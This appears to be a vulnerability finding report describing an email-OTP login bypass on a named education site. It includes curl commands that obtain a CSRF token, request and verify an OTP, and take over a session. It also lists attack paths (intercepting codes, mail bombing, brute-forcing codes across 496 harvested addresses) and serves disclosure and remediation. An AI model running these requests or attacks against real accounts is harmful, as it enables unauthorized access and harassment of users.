# F13 - Email OTP Login Bypass

**Severity:** HIGH  
**Status:** EXISTS  
**Date found:** 2026-10-22  
**Date rechecked:** 2026-12-23  

---

## What It Is

The Django email-OTP flow authenticates a candidate without Firebase and without a password, just an email address and a 6-digit code.

It's the second independent way into candidate accounts, and it doesn't rely on the Firebase takeover at all.

## How It Works

```
Step 1: POST /auth/otp/request/ {email: "victim@example.com"}
→ 200 {"success": true, "message": "If that email is valid, we've sent a code."}

Step 2: POST /auth/otp/verify/ {email: "victim@example.com", code: "123456"}
→ 200 {"success": true, "redirect_url": "/"}  ← full authenticated session
```

## Key Properties

| Property | Impact |
|----------|--------|
| Challenge keyed by email, not session | Code verifies from any browser |
| Independent of Firebase | Works for the 301 addresses that already have Firebase identity (F2b can't reach them) |
| 6-digit code | Practical to brute-force at scale |
| CSRF now required | Hardened from original (need to visit login page first) |
| 10 tries per 240s per email | Lockout is server-side |

## Why It Matters

F2b (Firebase signup → callback) only works for addresses that **don't already have a Firebase identity** (signUp returns EMAIL_EXISTS for registered addresses).

301 of 496 harvested addresses already hold a Firebase identity. F2b can't reach them.

The OTP flow is independent, so it works for all of them, including the ones F2b can't reach.

**Together, F2b + F13 cover the entire candidate population.**

## How to Exploit

```bash
# Step 1: Get CSRF cookie from login page
curl -s -c /tmp/otp.txt 'https://beta.nptel.ac.in/auth/login/?next=/' -o /dev/null
CSRFTOKEN=$(grep csrftoken /tmp/otp.txt | awk '{print $NF}')

# Step 2: Request OTP
curl -s -b /tmp/otp.txt -c /tmp/otp.txt \
  -X POST "https://beta.nptel.ac.in/auth/otp/request/" \
  -H "Content-Type: application/json" \
  -H "X-CSRFToken: $CSRFTOKEN" \
  -H "Referer: https://beta.nptel.ac.in/auth/login/" \
  -d '{"email":"victim@example.com","next":"/"}'
→ 200 {"success": true, "message": "If that valid..."}

# Step 3: Verify OTP (with real code from SMS/email)
curl -s -b /tmp/otp.txt -c /tmp/otp.txt \
  -X POST "https://beta.nptel.ac.in/auth/otp/verify/" \
  -H "Content-Type: application/json" \
  -H "X-CSRFToken: $CSRFTOKEN" \
  -H "Referer: https://beta.nptel.ac.in/auth/login/" \
  -d '{"email":"victim@example.com","code":"123456","next":"/"}'
→ 200 {"success": true, "redirect_url": "/"}  ← session obtained
```

## Attack Paths

1. **Social engineering** - Request OTP, intercept SMS, use code
2. **Mail bombing** - OTP request has no rate limit per recipient (CSRF is trivial to get)
3. **Brute-force** - 10 tries per 240s, 6-digit code, practical at population scale

## Current Status

**EXISTS.** OTP flow works with CSRF cookie. CSRF was added as a hardening measure but doesn't close the vulnerability.

## Related Findings

- **f1-open-signup/** - The complementary path (Firebase signup)
- **f2-email-verified-gate/** - The path F2b uses (now patched)
- **f10-persistence/** - OTP session also persistent
- **f11-rate-limit/** - Companion: no rate limit on OTP request
